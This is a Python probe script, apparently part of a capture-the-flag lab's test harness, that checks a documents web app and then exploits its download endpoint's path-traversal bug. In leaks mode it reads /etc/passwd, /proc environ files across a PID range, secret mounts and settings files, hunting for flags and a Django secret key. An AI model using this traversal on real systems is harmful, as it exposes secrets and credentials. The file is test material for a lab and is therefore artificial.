"""Runs inside a helper container on the team network. Standard library only.

    python probe.py BASE_URL baseline   # normal use of the documents page
    python probe.py BASE_URL leaks      # read sensitive files through the bug, look for the flag

Prints one JSON object with what it saw; the host-side test asserts on it.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"FLAG\{")


def client():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar)), jar


def fetch(opener, url):
    try:
        r = opener.open(url, timeout=10)
        return r.status, r.read().decode(errors="replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers)


def download(opener, base, name):
    return fetch(opener, f"{base}/download/?" + urllib.parse.urlencode({"file": name}))


def baseline(base):
    out = {}
    pages = {}
    opener, jar = client()

    status, body, _ = fetch(opener, f"{base}/healthz")
    out["healthz"] = [status, body]

    status, index, _ = fetch(opener, f"{base}/")
    pages["/"] = index
    out["index_status"] = status
    out["links"] = re.findall(r'href="/download/\?file=([^"]+)"', index)

    out["downloads"] = {}
    for name in out["links"]:
        status, body, headers = fetch(opener, f"{base}/download/?file={name}")
        pages[f"download {name}"] = body
        out["downloads"][name] = [status, len(body), headers.get("Content-Type")]

    out["errors"] = {}
    for name in ["missing.txt", "", ".", "..", "staff-handbook.txt/", "\x00"]:
        status, body, _ = download(opener, base, name)
        out["errors"][repr(name)] = status
        pages[f"error {name!r}"] = body
    status, body, _ = fetch(opener, f"{base}/download/")
    out["errors"]["no parameter"] = status
    pages["no parameter"] = body
    out["cookies"] = sorted(c.name for c in jar)

    out["other_paths"] = {}
    for path in ["/admin/", "/static/", "/media/", "/debug/", "/does-not-exist", "/.env",
                 "/documents.sqlite3", "/tmp/documents.sqlite3", "/lab.toml",
                 "/download/../internal/flag.txt", "/internal/flag.txt"]:
        status, body, _ = fetch(opener, f"{base}{path}")
        out["other_paths"][path] = status
        pages[path] = body
    out["debug_markers"] = [p for p, b in pages.items()
                            if "Traceback" in b or "DEBUG = True" in b]
    out["flag_seen_on"] = [p for p, b in pages.items() if FLAG_RE.search(b)]
    return out


def leaks(base):
    """Everything the bug can reach that might hold the flag or a secret."""
    opener, _ = client()
    out = {"read": {}, "flag_in": [], "ctf_flags_in": [], "secret_key_in": []}

    status, loadavg, _ = download(opener, base, "/proc/loadavg")
    last_pid = int(loadavg.split()[-1]) if status == 200 else 200
    names = ["/proc/self/environ", "/proc/self/cmdline", "/proc/self/status",
             "/proc/1/environ", "/proc/1/cmdline", "/tmp/documents.sqlite3",
             "../../documents.sqlite3", "/app/config/settings.py", "/etc/passwd",
             "/proc/self/mountinfo", "/run/secrets/ctf_flags", "/.dockerenv"]
    names += [f"/proc/{pid}/environ" for pid in range(1, last_pid + 20)]
    for name in names:
        status, body, _ = download(opener, base, name)
        if status != 200:
            continue
        out["read"][name] = len(body)
        if FLAG_RE.search(body):
            out["flag_in"].append(name)
        if "CTF_FLAGS" in body:
            out["ctf_flags_in"].append(name)
        if "DJANGO_SECRET_KEY" in body:
            out["secret_key_in"].append(name)

    status, passwd, _ = download(opener, base, "/etc/passwd")
    m = re.search(r"^app:[^:]*:(\d+):", passwd, re.M)
    out["app_uid"] = int(m.group(1)) if m else None
    out["flag_relative"] = download(opener, base, "../internal/flag.txt")[1].strip()
    out["flag_absolute"] = download(opener, base, "/tmp/storage/internal/flag.txt")[1].strip()
    return out


if __name__ == "__main__":
    base, mode = sys.argv[1].rstrip("/"), sys.argv[2]
    print(json.dumps({"baseline": baseline, "leaks": leaks}[mode](base)))
